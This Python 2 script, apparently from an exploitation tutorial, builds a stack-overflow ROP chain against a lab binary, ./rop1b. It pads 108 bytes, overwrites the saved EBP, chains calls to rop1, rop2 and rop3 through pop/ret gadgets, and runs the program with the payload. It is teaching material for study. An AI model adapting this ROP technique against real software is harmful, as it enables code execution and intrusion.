#!/usr/bin/env python
# payload.py - build the 2nd ROP chain with struct.pack and run ./rop1b with it (Python 2)
#
# Replace the six addresses below with the values you read in gdb (steps 5-4 and 5-6).
import os
import struct

pop_ret     = 0x5655601e   # ropgadget: popret
pop_pop_ret = 0x5655630a   # ropgadget: pop2ret
rop1        = 0x565561b9   # p rop1
rop2        = 0x565561e4   # p rop2
rop3        = 0x56556212   # p rop3
exit_addr   = 0xf7e11950   # p exit  (can differ from PC to PC)

# Overflow: 108 bytes up to the saved EBP, then the saved EBP itself
payload  = "A" * 108
payload += "BBBB"

# rop1()
payload += struct.pack("I", rop1)

# rop2(0xbeefbeef): the function, where it returns to (pop; ret), its argument
payload += struct.pack("I", rop2)
payload += struct.pack("I", pop_ret)
payload += struct.pack("I", 0xbeefbeef)

# rop3(0xdeaddead, 0xc0dec0de): the function, where it returns to (pop; pop; ret), its two arguments
payload += struct.pack("I", rop3)
payload += struct.pack("I", pop_pop_ret)
payload += struct.pack("I", 0xdeaddead)
payload += struct.pack("I", 0xc0dec0de)

# exit()
payload += struct.pack("I", exit_addr)

# Hand the payload to the vulnerable program as its first argument
os.system("./rop1b '" + payload + "'")
